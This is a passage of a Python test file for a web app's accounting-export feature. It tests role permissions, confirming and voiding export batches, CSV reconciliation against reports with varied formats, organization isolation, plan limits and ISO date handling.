    manager_headers = org_header(app, manager, org)
    clerk_headers = org_header(app, clerk, org)
    # Choosing the accounts is organization configuration, so the owner does it.
    assert client.put("/api/accounting/settings", json={"defaultAccount": "6000"},
                      headers=org_header(app, owner, org)).status_code == 200
    # The accountant may produce a file...
    batch = export(client, clerk_headers).get_json()["export"]["id"]
    # ...but not take it back.
    assert client.post(f"/api/accounting/exports/{batch}/void", json={"reason": "x"},
                       headers=clerk_headers).status_code == 403
    assert client.post(f"/api/accounting/exports/{batch}/void", json={"reason": "x"},
                       headers=manager_headers).status_code == 200


def test_confirming_marks_the_batch_and_its_items_and_is_repeatable(app, client, owner):
    from models import AccountingExportItem

    headers, _ = ready(app, client, owner)
    batch = export(client, headers).get_json()["export"]["id"]

    first = client.post(f"/api/accounting/exports/{batch}/confirm", headers=headers).get_json()
    again = client.post(f"/api/accounting/exports/{batch}/confirm", headers=headers).get_json()
    assert first["export"]["status"] == again["export"]["status"] == "confirmed"
    assert first["export"]["confirmedBy"] is not None
    with app.app_context():
        assert {i.status for i in AccountingExportItem.query.all()} == {"confirmed"}


# ─── Reconciliation ──────────────────────────────────────────────────────────
def _two_bills(app, client, owner):
    headers = auth_header(app, owner)
    configure(client, headers)
    acme = make_supplier(app, owner, name="Acme Supplies Ltd")
    make_invoice(app, owner, number="INV-100", supplier_id=acme)
    make_invoice(app, owner, number="INV-200", supplier_id=acme)
    return headers, export(client, headers).get_json()["export"]["id"]


def reconcile(client, headers, batch, csv_text):
    return client.post(f"/api/accounting/exports/{batch}/reconcile",
                       json={"csv": csv_text}, headers=headers)


def test_a_report_containing_every_bill_confirms_the_batch(app, client, owner):
    headers, batch = _two_bills(app, client, owner)
    report = "Bill No,Vendor,Total\nINV-100,Acme Supplies Ltd,1075.00\nINV-200,Acme Supplies Ltd,1075.00\n"
    body = reconcile(client, headers, batch, report).get_json()
    assert body["summary"] == {"found": 2, "missing": 0, "unexpected": 0,
                               "missingRefs": [], "reportRows": 2}
    assert body["export"]["status"] == "confirmed"
    assert body["export"]["reconciledAt"]


def test_a_bill_the_import_dropped_is_marked_missing_and_comes_back(app, client, owner):
    """The failure queue: the rows an import silently dropped return as
    exportable instead of being lost."""
    from models import AccountingExportItem

    headers, batch = _two_bills(app, client, owner)
    body = reconcile(client, headers, batch, "Bill No,Vendor\nINV-100,Acme Supplies Ltd\n").get_json()

    assert body["summary"]["found"] == 1
    assert body["summary"]["missing"] == 1
    assert body["summary"]["missingRefs"] == ["INV-200"]
    assert body["export"]["status"] == "exported", "not confirmed while something is missing"

    with app.app_context():
        missing = AccountingExportItem.query.filter_by(ref="INV-200").one()
        assert missing.status == "missing" and missing.live_key is None
    assert [r["ref"] for r in preview(client, headers)["records"]] == ["INV-200"]


@pytest.mark.parametrize("report", [
    "Bill Number;Name\nINV-100;Acme Supplies Ltd\nINV-200;Acme Supplies Ltd\n",     # semicolons
    "﻿*InvoiceNumber,*ContactName\nINV-100,Acme Supplies Ltd\nINV-200,Acme Supplies Ltd\n",
    "Num\tPayee\nINV-100\tAcme Supplies Ltd\nINV-200\tAcme Supplies Ltd\n",           # tabs
    "reference,supplier\n inv-100 ,ACME SUPPLIES LTD\nINV-200,Acme Supplies Ltd\n",   # case, spaces
])
def test_the_report_may_use_any_heading_delimiter_or_case(app, client, owner, report):
    """Every accounting system calls the column something different."""
    headers, batch = _two_bills(app, client, owner)
    assert reconcile(client, headers, batch, report).get_json()["summary"]["found"] == 2


def test_the_same_number_from_a_different_vendor_does_not_count(app, client, owner):
    """Two suppliers can both legitimately send INV-100."""
    headers, batch = _two_bills(app, client, owner)
    report = "Bill No,Vendor\nINV-100,Somebody Else Ltd\nINV-200,Acme Supplies Ltd\n"
    summary = reconcile(client, headers, batch, report).get_json()["summary"]
    assert summary["found"] == 1 and summary["missingRefs"] == ["INV-100"]


def test_extra_rows_in_the_report_are_counted_not_treated_as_errors(app, client, owner):
    headers, batch = _two_bills(app, client, owner)
    report = "Bill No,Vendor\nINV-100,Acme Supplies Ltd\nINV-200,Acme Supplies Ltd\nOLD-1,Acme Supplies Ltd\n"
    summary = reconcile(client, headers, batch, report).get_json()["summary"]
    assert summary["unexpected"] == 1 and summary["missing"] == 0


def test_a_report_with_no_bill_number_column_is_refused_not_read_as_all_missing(app, client, owner):
    """Reconciling against nothing and reporting that every bill is missing
    would be worse than refusing."""
    headers, batch = _two_bills(app, client, owner)
    response = reconcile(client, headers, batch, "Colour,Size\nred,L\nblue,M\n")
    assert response.status_code == 400
    assert response.get_json()["code"] == "NO_NUMBER_COLUMN"


def test_an_empty_report_is_refused(app, client, owner):
    headers, batch = _two_bills(app, client, owner)
    assert reconcile(client, headers, batch, "").get_json()["code"] == "REPORT_REQUIRED"
    assert reconcile(client, headers, batch, "Bill No\n").get_json()["code"] == "EMPTY_REPORT"


def test_a_report_can_be_uploaded_as_a_file(app, client, owner):
    headers, batch = _two_bills(app, client, owner)
    response = client.post(
        f"/api/accounting/exports/{batch}/reconcile",
        data={"file": (io.BytesIO(b"Bill No,Vendor\nINV-100,Acme Supplies Ltd\nINV-200,Acme Supplies Ltd\n"),
                       "bills.csv")},
        headers=headers, content_type="multipart/form-data")
    assert response.get_json()["summary"]["found"] == 2


def test_an_oversized_report_is_refused(app, client, owner):
    headers, batch = _two_bills(app, client, owner)
    response = reconcile(client, headers, batch, "Bill No\n" + "x\n" * (2 * 1024 * 1024))
    assert response.status_code == 413


def test_only_a_bills_export_can_be_reconciled_and_not_a_voided_one(app, client, owner):
    headers, _ = ready(app, client, owner)
    vendors = export(client, headers, kind="vendors").get_json()["export"]["id"]
    assert reconcile(client, headers, vendors, "Bill No\nx\n").get_json()["code"] == "NOT_BILLS"

    batch = export(client, headers).get_json()["export"]["id"]
    client.post(f"/api/accounting/exports/{batch}/void", json={"reason": "x"}, headers=headers)
    assert reconcile(client, headers, batch, "Bill No\nx\n").get_json()["code"] == "VOIDED"


# ─── Tenancy and plans ───────────────────────────────────────────────────────
def test_another_organizations_batches_are_invisible(app, client, owner):
    headers, _ = ready(app, client, owner)
    batch = export(client, headers).get_json()["export"]["id"]

    other = make_user(app, email="other@example.com", plan="pro")
    theirs = auth_header(app, other)
    assert client.get("/api/accounting/exports", headers=theirs).get_json()["exports"] == []
    for method, path in (("get", f"/api/accounting/exports/{batch}"),
                         ("get", f"/api/accounting/exports/{batch}/download"),
                         ("post", f"/api/accounting/exports/{batch}/confirm"),
                         ("post", f"/api/accounting/exports/{batch}/void")):
        response = getattr(client, method)(path, json={"reason": "x"}, headers=theirs)
        assert response.status_code in (403, 404), path


def test_another_organizations_invoices_never_appear_in_a_preview(app, client, owner):
    other = make_user(app, email="other2@example.com", plan="pro")
    other_headers = auth_header(app, other)
    configure(client, other_headers)
    make_invoice(app, other, supplier_id=make_supplier(app, other))

    headers = auth_header(app, owner)
    configure(client, headers)
    assert preview(client, headers)["scanned"] == 0


def test_a_viewer_cannot_export(app, client, owner):
    org = make_org(app, owner, plan="pro")
    watcher = make_user(app, email="watcher@example.com")
    join_org(app, org, watcher, VIEWER)
    headers = org_header(app, watcher, org)
    assert export(client, headers).status_code == 403
    assert client.get("/api/accounting/preview", headers=headers).status_code == 403


def test_the_free_plan_has_no_accounting_export(app, client):
    free = make_user(app, email="free@example.com", plan="free")
    assert client.get("/api/accounting/settings",
                      headers=auth_header(app, free)).status_code == 402


def test_dates_in_the_file_are_iso_never_reformatted_by_locale(app):
    """"05/11/2026" is the 5th of November or the 11th of May depending on
    who is reading it, so a date that is not ISO is treated as unreadable and
    the invoice is held, not guessed at."""
    assert engine._iso("2026-11-05") == "2026-11-05"
    assert engine._iso("05/11/2026") is None
    assert engine._iso(None) is None
    assert date.fromisoformat(engine._iso("2026-11-05T10:00:00")) == date(2026, 11, 5)
